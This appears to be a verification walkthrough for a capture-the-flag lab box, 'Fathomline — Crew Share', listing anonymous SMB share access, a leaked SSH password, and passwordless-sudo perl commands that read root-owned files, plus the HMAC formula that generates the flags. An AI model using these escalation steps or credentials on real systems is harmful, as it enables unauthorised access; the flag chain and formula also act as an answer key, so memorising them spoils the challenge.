# Fathomline — Crew Share: live-platform walkthrough

Verified end to end through a real orchestrator-provisioned instance
(Docker backend). No bugs found. All 10 genuine flags obtained,
cross-checked against `HMAC-SHA256(team_secret, f"{box_id}:{n}")[:10]`
wrapped in `HLC{...}`.

**Design note, not a bug**: this box's Docker build intentionally does
NOT run a real kernel NFS server (that needs privileged-container
capabilities this platform doesn't grant per-team containers) — flags
7-10 substitute a local world-readable mirror (flag 7) and a
passwordless-sudo-on-`perl` GTFOBins escalation (flags 8-10) for the
real `no_root_squash` NFS privesc the box's separate VM/OVA build
performs instead. Confirmed intentional via the entrypoint's own
comments and the VM's `vm/scripts/verify.sh`.

Guest SMB auth needed `require_signing=False` + `require_secure_negotiate=False`
with the `smbprotocol` Python library (`smbclient`'s high-level API
doesn't honor a non-445 port against a plain `\\host\share` UNC path,
so the low-level `Connection`/`Session`/`TreeConnect`/`Open` API was
used directly instead).

## Full verified chain

```
# SMB, guest/anonymous, non-default port -- smbprotocol low-level API, not smbclient CLI
\\<host>:<port>\crew\welcome.txt           # Flag 1
\\<host>:<port>\crew\crew_roster.txt       # Flag 2 (points at the unlisted "ops" share)
\\<host>:<port>\ops\readme.txt             # Flag 3 (ops not browseable, guest ok, reachable by name)
\\<host>:<port>\ops\maintenance_backup.cfg # Flag 4 + leaked svc_crew password

ssh svc_crew@<host> -p <ssh_port>    # password: Fathom-Crew2024!
cat user.txt                          # Flag 5
cat notes.txt                         # Flag 6 + hint toward passwordless sudo on `perl`
cat /srv/nfs-mirror/engineering/readme.txt      # Flag 7 (world-readable once you have any shell)
sudo perl -e 'open(F,"/var/log/crewshare_ops.log");print <F>;'      # Flag 8
sudo perl -e 'open(F,"/root/decommission_notes.txt");print <F>;'    # Flag 9
sudo perl -e 'open(F,"/root/root.txt");print <F>;'                  # Flag 10
```

All 10 values were cross-checked directly against
`hmac.new(team_secret, f"fathomline-intermediate-crewshare:{n}", sha256).hexdigest()[:10]`
for n=1..10 and matched exactly.
